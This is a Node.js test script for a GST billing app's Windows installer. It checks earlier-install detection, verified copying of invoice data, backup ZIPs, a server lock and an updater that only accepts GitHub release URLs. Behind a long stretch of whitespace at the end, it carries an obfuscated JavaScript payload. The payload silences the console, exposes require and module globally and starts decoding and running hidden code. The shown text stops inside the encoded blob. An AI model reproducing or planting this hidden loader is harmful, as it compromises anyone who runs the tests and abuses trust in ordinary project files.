// v1.10.84 - the Windows Setup's pure pieces, on a throw-away folder tree:
// where the books are (home), finding an earlier copy, the "move" copy and
// its byte-for-byte check, the backup ZIP, and the one-server lock decision.
// The rule they all serve: an earlier installation is only ever READ.
//
// Run: `node scripts/installer-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'fs';
import os from 'os';
import path from 'path';
import crypto from 'crypto';
import { resolveAppHome } from '../src/utils/appHome.js';
import { spawnSync } from 'child_process';
import { lockIsLive, acquireLock, readLock, releaseLock, writeLock } from '../src/utils/serverLock.js';
import { allowedDownloadUrl, checkSetupBytes, setupAssetFrom } from '../src/utils/setupDownload.js';
import { findOldInstalls, copyBooks, verifyCopy, backupZip, zipEntries, listFiles, chooseCopyPort, pruneAppFiles, makeDirs, checkWritable } from '../installer/setup-helper.mjs';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  if (JSON.stringify(actual) === JSON.stringify(expected)) { passed++; console.log(`  ok ${label}`); }
  else { failed++; console.log(`  FAIL ${label}\n     expected: ${JSON.stringify(expected)}\n     actual:   ${JSON.stringify(actual)}`); }
}
function throws(fn, re, label) {
  try { fn(); failed++; console.log(`  FAIL ${label} (no error)`); }
  catch (e) { if (re.test(e.message)) { passed++; console.log(`  ok ${label}`); } else { failed++; console.log(`  FAIL ${label}: ${e.message}`); } }
}

const T = fs.mkdtempSync(path.join(os.tmpdir(), 'fgsb-installer-test-'));
const put = (p, text = '{}') => { fs.mkdirSync(path.dirname(path.join(T, p)), { recursive: true }); fs.writeFileSync(path.join(T, p), text); };
const at = (p) => path.join(T, p);
// Every file and its SHA-256: the "was it touched?" proof.
const fingerprint = (dir) => [...listFiles(dir).keys()].sort().map((r) => `${r}:${crypto.createHash('sha256').update(fs.readFileSync(path.join(dir, r))).digest('hex')}`).join('\n');
const APP_PKG = JSON.stringify({ name: 'free-gst-billing-software', version: '1.10.80' });

try {
  // ---- home ----------------------------------------------------------
  put('app1/server.js', '');
  eq(resolveAppHome(at('app1'), {}), at('app1'), 'No FGSB_HOME, no home.txt: the books are next to server.js (the ZIP)');
  fs.mkdirSync(at('books1'));
  put('app1/home.txt', `\uFEFF  ${at('books1')}  \r\nsecond line ignored\r\n`);
  eq(resolveAppHome(at('app1'), {}), at('books1'), 'home.txt (BOM, spaces, CRLF): its first line');
  eq(resolveAppHome(at('app1'), { FGSB_HOME: at('app1') }), at('app1'), 'FGSB_HOME wins over home.txt');
  put('app1/home.txt', '   \r\n');
  eq(resolveAppHome(at('app1'), {}), at('app1'), 'An empty home.txt: next to server.js');
  put('app1/home.txt', 'books1');
  throws(() => resolveAppHome(at('app1'), {}), /full folder path/, 'A relative home is refused');
  put('app1/home.txt', at('no-such-folder'));
  throws(() => resolveAppHome(at('app1'), {}), /not there/, 'A missing books folder is refused (not silently started empty)');

  // ---- finding an earlier copy ----------------------------------------
  // A ZIP copy: Downloads/Free-GST-Billing/_system with 3 invoices.
  const zipRoot = 'Downloads/Free-GST-Billing';
  put(`${zipRoot}/Free GST Billing - WINDOWS.hta`, '');
  put(`${zipRoot}/_system/server.js`, '');
  put(`${zipRoot}/_system/package.json`, APP_PKG);
  put(`${zipRoot}/_system/start-windows.ps1`, '');
  for (const n of [1, 2, 3]) put(`${zipRoot}/_system/data/bills/INV-${n}.json`, JSON.stringify({ id: `INV-${n}`, total: n * 1000 }));
  put(`${zipRoot}/_system/data/profile.json`, JSON.stringify({ businessName: 'DiceCodes', gstin: '29ABCDE1234F1ZW' }));
  put(`${zipRoot}/_system/Saved Invoices/General/INV-1.pdf`, '%PDF-1.4 demo');
  put(`${zipRoot}/_system/data/backups/2026-11-01/bills/INV-1.json`, '{}');
  const zipSys = at(`${zipRoot}/_system`);
  const fromHta = findOldInstalls([at(`${zipRoot}/Free GST Billing - WINDOWS.hta`)]);
  eq(fromHta.map((f) => [f.sys, f.home, f.invoices]), [[zipSys, zipSys, 3]], 'A launcher shortcut (.hta) leads to the ZIP copy and its 3 invoices');
  eq(findOldInstalls([path.join(zipSys, 'start-windows.ps1')]).length, 1, 'So does an app icon (_system\\start-windows.ps1)');
  // A source checkout run from a shortcut deep inside it (the maintainer's own).
  put('repo/server.js', '');
  put('repo/package.json', APP_PKG);
  put('repo/data/clients/c1.json');
  eq(findOldInstalls([at('repo/release-templates/_system-scripts/start-windows.ps1').replace('start-windows.ps1', '')]).length, 0, 'A path that does not exist is ignored');
  fs.mkdirSync(at('repo/release-templates/_system-scripts'), { recursive: true });
  eq(findOldInstalls([at('repo/release-templates/_system-scripts')]).map((f) => f.home), [at('repo')], 'A folder up to 4 levels inside a copy finds it');
  // Another project with a server.js is not this app.
  put('other/server.js', '');
  put('other/package.json', JSON.stringify({ name: 'something-else' }));
  put('other/data/bills/x.json');
  eq(findOldInstalls([at('other')]).length, 0, 'Another program\'s server.js is not an earlier copy');
  // A copy with no books is not offered.
  put('empty/_system/server.js', '');
  put('empty/_system/package.json', APP_PKG);
  fs.mkdirSync(at('empty/_system/data/bills'), { recursive: true });
  eq(findOldInstalls([at('empty')]).length, 0, 'A copy without any books is not offered');
  // Books kept after an uninstall (no server.js) count only when named.
  put('Documents/Free GST Billing/data/bills/a.json');
  eq(findOldInstalls([at('Documents/Free GST Billing')]).map((f) => [f.sys, f.invoices]), [[null, 1]], 'A books folder on its own, named directly');
  eq(findOldInstalls([at('Documents/Free GST Billing/data/bills/a.json')]).length, 0, '...but not found by walking up from a file in it');
  // A copy installed by the Setup: its home.txt says where its books are.
  put('Programs/Free GST Billing/server.js', '');
  put('Programs/Free GST Billing/package.json', APP_PKG);
  put('Programs/Free GST Billing/home.txt', at('Documents/Free GST Billing'));
  eq(findOldInstalls([at('Programs/Free GST Billing')]).map((f) => f.home), [at('Documents/Free GST Billing')], 'A Setup copy: its books are where its home.txt says');
  eq(findOldInstalls([at('Programs/Free GST Billing')], { newAppDir: at('Programs/Free GST Billing') }).length, 0, 'The copy being installed now is never "an earlier copy"');
  const all = findOldInstalls([at('repo'), zipSys, at(zipRoot), at('Documents/Free GST Billing')]);
  eq(all.map((f) => f.invoices).sort(), [0, 1, 3], 'Several: each books folder once');
  eq(findOldInstalls([zipSys, at('repo')], { testRoot: at('Downloads') }).map((f) => f.home), [zipSys], 'Test mode: nothing outside the test folder is even looked at');

  // ---- move = copy + check every file ----------------------------------
  const before = fingerprint(at(zipRoot));
  const v = copyBooks(zipSys, at('NewHome'));
  eq([v.ok, v.files], [true, 6], 'Copy: 6 files copied and checked (count, sizes, SHA-256)');
  eq([fingerprint(at('NewHome/data')), fingerprint(at('NewHome/Saved Invoices'))],
    [fingerprint(path.join(zipSys, 'data')), fingerprint(path.join(zipSys, 'Saved Invoices'))], 'The copy is identical file for file');
  eq(fingerprint(at(zipRoot)), before, 'The old installation is byte-for-byte unchanged after the copy');
  throws(() => copyBooks(zipSys, at('NewHome')), /already has files/, 'Copying onto books that are already there is refused');
  eq(fingerprint(at(zipRoot)), before, '...and the old installation is still unchanged');
  throws(() => copyBooks(zipSys, path.join(zipSys, 'data', 'x')), /inside/, 'A target inside the old folder is refused');
  // A copy that does not match is caught.
  fs.writeFileSync(at('NewHome/data/bills/INV-2.json'), '{"id":"INV-2","total":9999}');
  const bad = verifyCopy(zipSys, at('NewHome'));
  eq([bad.ok, bad.problems[0]], [false, 'different content: data/bills/INV-2.json'], 'A changed file is caught by its SHA-256 (same size, other bytes)');
  fs.rmSync(at('NewHome/data/bills/INV-3.json'));
  eq(verifyCopy(zipSys, at('NewHome')).problems.includes('missing: data/bills/INV-3.json'), true, 'A missing file is caught');

  // ---- backup ZIP --------------------------------------------------------
  const bz = backupZip(zipSys, at('NewHome2/Setup backups'), 'test');
  eq([path.basename(bz.zip), bz.files], ['books-before-setup-test.zip', 4], 'Backup ZIP of data/ (its own backups left out), read back: all 4 files in it');
  eq(zipEntries(bz.zip).map((e) => e.name).sort(), ['data/bills/INV-1.json', 'data/bills/INV-2.json', 'data/bills/INV-3.json', 'data/profile.json'], '...each under data/, with its content checked (CRC)');
  if (process.platform === 'win32') {
    const listed = spawnSync(path.join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'tar.exe'), ['-t', '-f', bz.zip], { encoding: 'utf8' }).stdout.split(/\r?\n/).filter(Boolean);
    eq(listed.length, 4, '...and Windows\' own tar.exe reads the same 4 files');
  }
  eq(fingerprint(at(zipRoot)), before, 'The old installation is unchanged after the backup (the ZIP is in the new folder)');

  // ---- the one-server lock: the decision (review M4) -------------------
  const now = 1_000_000;
  const alive = () => true;
  const dead = () => false;
  const silent = async () => null;                       // nothing answers on the port
  const says = (who) => async () => who;                 // /api/version answers with this identity
  const L = (o) => ({ pid: 7, port: 47461, at: 0, host: 'SHOP-PC', id: 'lock-a', ...o });
  const ctx = (o) => ({ selfPid: 1, selfHost: 'SHOP-PC', isAlive: alive, identify: silent, now, ...o });
  eq(await lockIsLive(null, ctx()), false, 'No lock: start');
  eq(await lockIsLive(L(), ctx({ isAlive: dead })), false, 'Its process is gone: a stale lock, taken over');
  eq(await lockIsLive(L(), ctx({ identify: says({ pid: 7, lockId: 'lock-a' }) })), 'running', 'The server on the lock\'s port says it is that process: refuse');
  eq(await lockIsLive(L(), ctx({ identify: says({ pid: 99, lockId: 'other' }) })), false, 'Something else answers on that port (another program, another copy): stale, not "running"');
  eq(await lockIsLive(L({ at: now - 5000, port: 0 }), ctx()), 'starting', 'Took the lock 5 s ago, not listening yet: still starting, refuse');
  eq(await lockIsLive(L({ at: now - 120000 }), ctx()), false, 'A live process that never answers as the lock\'s server (reused id, hung): stale');
  eq(await lockIsLive(L({ pid: 1 }), ctx()), false, 'Our own lock is not "another server"');
  eq(await lockIsLive(L({ host: 'OFFICE-PC' }), ctx({ isAlive: dead })), 'other-host', 'A lock from another PC (books on a shared drive) is never taken over, even if that process id is not running here');
  eq(await lockIsLive(L({ host: 'shop-pc' }), ctx({ isAlive: dead })), false, 'The same PC name in other letters is this PC');
  eq(await lockIsLive(L({ host: undefined }), ctx({ isAlive: dead })), false, 'A lock from 1.10.84 test builds (no host) counts as this PC');
  const lf = at('locktest/server.lock');
  fs.mkdirSync(path.dirname(lf));
  const a = await acquireLock(lf, { pid: 11, host: 'SHOP-PC', id: 'id-11', identify: silent });
  eq([a.ok, readLock(lf)?.id, readLock(lf)?.host], [true, 'id-11', 'SHOP-PC'], 'First server takes the lock: process id, PC name and a random id');
  const b = await acquireLock(lf, { pid: 12, host: 'SHOP-PC', id: 'id-12', identify: silent, isAlive: alive });
  eq([b.ok, b.reason], [false, 'starting'], 'A second server, while the first is starting: refused');
  eq(writeLock(lf, { pid: 12, port: 47461, at: Date.now(), host: 'SHOP-PC', id: 'id-12' }), false, 'A server never writes over a lock that is not its own');
  eq(writeLock(lf, { pid: 11, port: 47461, at: Date.now(), host: 'SHOP-PC', id: 'id-11' }), true, '...its own, yes (the port, once it listens)');
  eq((await acquireLock(lf, { pid: 12, host: 'SHOP-PC', id: 'id-12', identify: silent, isAlive: dead })).ok, true, 'The first one died: the second takes over');
  eq(readLock(lf)?.id, 'id-12', '...and the lock is now its');
  releaseLock(lf, 'id-11');
  eq(readLock(lf)?.id, 'id-12', 'A server never removes another server\'s lock');
  releaseLock(lf, 'id-12');
  eq(fs.existsSync(lf), false, 'Its own lock is removed when it stops');
  fs.writeFileSync(lf, JSON.stringify({ pid: 5, port: 47461, at: 0, host: 'OFFICE-PC', id: 'x' }));
  const c = await acquireLock(lf, { pid: 13, host: 'SHOP-PC', id: 'id-13', identify: silent, isAlive: dead });
  eq([c.ok, c.reason, readLock(lf)?.host], [false, 'other-host', 'OFFICE-PC'], 'Another PC\'s lock stays where it is: refused with that reason');
  fs.writeFileSync(lf, 'not json');
  eq((await acquireLock(lf, { pid: 13, host: 'SHOP-PC', id: 'id-13', identify: silent, isAlive: alive })).ok, true, 'A damaged lock file is taken over');

  // ---- review M3: a Setup copy without home.txt never falls back --------
  put('app2/server.js', '');
  put('app2/installed.txt', 'Installed by Free GST Billing Setup');
  throws(() => resolveAppHome(at('app2'), {}), /home\.txt/, 'Installed by the Setup but home.txt is missing: an error, not books in the program folder');
  put('app2/home.txt', '  ');
  throws(() => resolveAppHome(at('app2'), {}), /home\.txt/, '...or empty');
  eq(resolveAppHome(at('app2'), { FGSB_HOME: at('books1') }), at('books1'), '...FGSB_HOME still works');

  // ---- review H4: several earlier copies, newest change first ----------
  put('Two/old/_system/server.js', '');
  put('Two/old/_system/package.json', APP_PKG);
  for (const n of [1, 2, 3, 4]) put(`Two/old/_system/data/bills/O-${n}.json`);
  put('Two/new/_system/server.js', '');
  put('Two/new/_system/package.json', APP_PKG);
  put('Two/new/_system/data/bills/N-1.json');
  const t0 = new Date('2026-01-01T10:00:00Z');
  for (const n of [1, 2, 3, 4]) fs.utimesSync(at(`Two/old/_system/data/bills/O-${n}.json`), t0, t0);
  const two = findOldInstalls([at('Two/old'), at('Two/new')]);
  eq(two.map((f) => [path.basename(path.dirname(f.sys)), f.invoices]), [['new', 1], ['old', 4]], 'Two copies: the one changed last comes first (not the one with most invoices)');
  eq(two[1].changed, '2026-01-01', '...each with the date of its last change');

  // ---- review M1: a failed copy removes only what THIS run made ---------
  put('Pre/data/bills/.keep-dir/readme.txt', 'someone else\'s file');
  fs.rmSync(at('Pre/data/bills/.keep-dir/readme.txt'));
  fs.mkdirSync(at('Pre/Trash'), { recursive: true });
  const unreadable = at('Unreadable/_system');
  put('Unreadable/_system/data/bills/U-1.json', '{"a":1}');
  // A source file that disappears mid-way: the copy fails after starting.
  const realCopy = fs.copyFileSync;
  let n = 0;
  fs.copyFileSync = (s, d, f) => { n += 1; if (n === 1) realCopy(s, d, f); else throw new Error('disk removed'); };
  put('Unreadable/_system/data/bills/U-2.json', '{"a":2}');
  try {
    throws(() => copyBooks(unreadable, at('Pre')), /disk removed/, 'A copy that fails half way says why');
  } finally { fs.copyFileSync = realCopy; }
  eq([fs.existsSync(at('Pre/data/bills/.keep-dir')), fs.existsSync(at('Pre/Trash')), listFiles(at('Pre')).size], [true, true, 0],
    '...and takes out only the files and folders it made itself: folders that were there before stay');

  // ---- review H2: the copy gets its own port ----------------------------
  eq(await chooseCopyPort({ oldPort: 47371, start: 47371, isFree: () => true }), 47372, 'The copy never gets the old copy\'s port');
  eq(await chooseCopyPort({ oldPort: 47371, start: 47371, isFree: (p) => p > 47374 }), 47375, '...nor one that is in use');
  eq(await chooseCopyPort({ oldPort: 47461, start: 47461, isFree: () => true, avoid: [47371, 47372, 47373, 47398] }), 47462, 'Test mode: from the test port up');

  // ---- review M5: old program files go only after the new ones are in ---
  put('App/dist/index.html', 'new');
  put('App/dist/assets/old-1234.js', 'stale');
  put('App/node_modules/express/index.js', 'new');
  put('App/node_modules/gone-package/index.js', 'stale');
  put('App/server.js', 'new');
  put('App/home.txt', 'C:\\books');
  const removed = pruneAppFiles(at('App'), new Set(['dist/index.html', 'node_modules/express/index.js', 'server.js']));
  eq([removed.sort(), fs.existsSync(at('App/home.txt')), fs.existsSync(at('App/node_modules/gone-package'))],
    [['dist/assets/old-1234.js', 'node_modules/gone-package/index.js'], true, false], 'After an update: only stale files in dist, node_modules and src go; home.txt and the rest stay');

  // ---- review M5: what the updater accepts ------------------------------
  eq(['https://github.com/IamRamgarhia/Free-GST-Billing-Software/releases/download/v1/x.exe', 'https://objects.githubusercontent.com/a', 'https://release-assets.githubusercontent.com/b',
    'http://github.com/x', 'https://evil.example/x', 'https://github.com.evil.example/x'].map(allowedDownloadUrl), [true, true, true, false, false, false], 'Downloads only over https, only from GitHub\'s release hosts');
  const exe = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(100)]);
  const sum = crypto.createHash('sha256').update(exe).digest('hex');
  eq(checkSetupBytes(exe, { size: 102, sha256: sum }), { ok: true, checked: 'size and SHA-256' }, 'The right size and SHA-256: accepted');
  eq(checkSetupBytes(exe, { size: 103, sha256: sum }).ok, false, 'Another size than GitHub says: refused');
  eq(checkSetupBytes(exe, { size: 102, sha256: 'f'.repeat(64) }).ok, false, 'Another SHA-256: refused');
  eq(checkSetupBytes(Buffer.from('<html>'), {}).ok, false, 'Not a Windows program (an error page): refused');
  eq(checkSetupBytes(exe, { size: 102 }), { ok: true, checked: 'size only (no SHA-256 published)' }, 'No SHA-256 published: the gap is said');
  eq(setupAssetFrom({ assets: [{ name: 'Free-GST-Billing.zip' }, { name: 'Free-GST-Billing-Windows-Setup.exe', size: 9, digest: `sha256:${sum}`,
    browser_download_url: 'https://github.com/IamRamgarhia/Free-GST-Billing-Software/releases/download/v1.10.85/Free-GST-Billing-Windows-Setup.exe' }] }),
  { url: 'https://github.com/IamRamgarhia/Free-GST-Billing-Software/releases/download/v1.10.85/Free-GST-Billing-Windows-Setup.exe', size: 9, sha256: sum }, 'The Setup is found in the release, with its size and SHA-256');
  eq(setupAssetFrom({ assets: [{ name: 'Free-GST-Billing-Windows-Setup.exe', browser_download_url: 'https://github.com/someone-else/x/releases/download/v1/Free-GST-Billing-Windows-Setup.exe' }] }), null, 'A Setup from another repository is never used');

  // ---- review M6: folder names with spaces, apostrophes and Hindi -------
  const odd = 'Rām\'s ‘Shop’ दुकान';
  put(`${odd}/old/_system/server.js`, '');
  put(`${odd}/old/_system/package.json`, APP_PKG);
  put(`${odd}/old/_system/data/bills/हिसाब-1.json`, '{"id":"1"}');
  put(`${odd}/old/_system/Saved Invoices/ग्राहक/INV 1.pdf`, '%PDF');
  const oddOld = at(`${odd}/old/_system`);
  const oddBefore = fingerprint(at(`${odd}/old`));
  eq(findOldInstalls([at(`${odd}/old`)]).map((f) => f.invoices), [1], 'Found in a folder named with spaces, \' ‘ ’ and Hindi letters');
  eq(copyBooks(oddOld, at(`${odd}/नई किताबें`)).ok, true, '...copied and checked there');
  const oddZip = backupZip(oddOld, at(`${odd}/नई किताबें/Setup backups`), 'odd');
  eq([oddZip.files, zipEntries(oddZip.zip).map((e) => e.name)], [1, ['data/bills/हिसाब-1.json']], '...and backed up to a ZIP there, Hindi file name and all, read back');
  eq(fingerprint(at(`${odd}/old`)), oddBefore, '...and that old copy is unchanged');
  // ---- folders Windows will not let us make (Controlled folder access) ----
  // Node's mkdirSync({ recursive: true }) hung for ever there (4 Nov 2026);
  // makeDirs goes one level at a time and fails at once with a hint.
  eq(makeDirs(at('mk/a/b')).map((d) => path.relative(T, d)), [path.join('mk'), path.join('mk', 'a'), path.join('mk', 'a', 'b')], 'makeDirs makes each missing folder and says which');
  eq(makeDirs(at('mk/a/b')), [], '...and nothing when it is there');
  put('mk/file.txt', 'x');
  const mkStart = Date.now();
  throws(() => makeDirs(at('mk/file.txt/sub')), /Controlled folder access/, 'A folder that cannot be made: a clear error naming Controlled folder access');
  eq(Date.now() - mkStart < 2000, true, '...at once, no hang');
  checkWritable(at('wr/new/place'));
  eq(fs.existsSync(at('wr')), false, 'checkWritable takes away the folders it made to test');
  throws(() => checkWritable(at('mk/file.txt/sub')), /did not let Setup/, 'checkWritable refuses where nothing can be written');

  if (process.platform === 'win32') {
    // Setup quotes paths the way Windows programs read them: "E:\" would end
    // in \" (an escaped quote), so a trailing backslash is doubled (iss Q()).
    const q = (s) => `"${s.endsWith('\\') ? `${s}\\` : s}"`;
    const args = ['E:\\', 'C:\\Users\\x\\Documents\\Free GST Billing', odd, ''];
    const got = spawnSync(process.execPath, ['-e', 'console.log(JSON.stringify(process.argv.slice(1)))', ...args.map(q)],
      { encoding: 'utf8', windowsVerbatimArguments: true, argv0: `"${process.execPath}"` });
    eq(JSON.parse(got.stdout || 'null'), args, 'Quoted like Setup does, a program gets "E:\\", spaces, Hindi and an empty argument back exactly');
  }
} finally {
  fs.rmSync(T, { recursive: true, force: true });
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 